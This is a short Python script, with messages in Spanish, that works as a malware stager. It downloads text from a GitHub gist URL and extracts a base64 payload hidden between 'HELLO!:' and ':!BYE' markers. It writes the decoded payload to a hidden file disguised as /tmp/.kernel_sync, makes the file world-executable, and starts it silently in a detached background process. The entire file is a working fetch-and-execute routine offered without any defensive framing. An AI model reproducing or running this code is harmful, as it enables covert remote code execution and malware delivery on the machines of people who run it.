import urllib.request
import base64
import re
import os
import subprocess

def ejecutar_payload(url_payload):
    print("[*] Ejecutando payload...")

    try:
        respuesta = urllib.request.urlopen(url_payload, timeout=10)
        contenido = respuesta.read().decode('utf-8')

        match = re.search(r'HELLO!:(.*?):!BYE', contenido, re.DOTALL)

        if not match:
            print("[!] No se han encontrado firmas mágicas en el texto.")
            return False

        payload_base64 = match.group(1).replace('\n', '').replace('\r', '').replace(' ', '').strip()

        caracteres_faltantes = len(payload_base64) % 4
        if caracteres_faltantes != 0:
            payload_base64 += '=' * (4 - caracteres_faltantes)
            print("[*] Padding de Base64 corregido")

        payload_bytes = base64.b64decode(payload_base64)
        ruta = '/tmp/.kernel_sync'

        with open(ruta, 'wb') as f:
            f.write(payload_bytes)

        os.chmod(ruta, 0o777)
        print(f"Ejecutando payload desde {ruta}")

        subprocess.Popen([ruta],
                         stdout=subprocess.DEVNULL,
                         stderr=subprocess.DEVNULL,
                         start_new_session=True)
        print("Payload ejecutado en segundo plano")
        return True

    except Exception as e:
        print(f"[!] Error durante la ejecución: {e}")
        return False

if __name__ == "__main__":
    URL_PRUEBA = "https://gist.github.com/4lvaro18/a2555d671615dfbe4f4e8e43d3ec9ea7/raw"
    ejecutar_payload(URL_PRUEBA)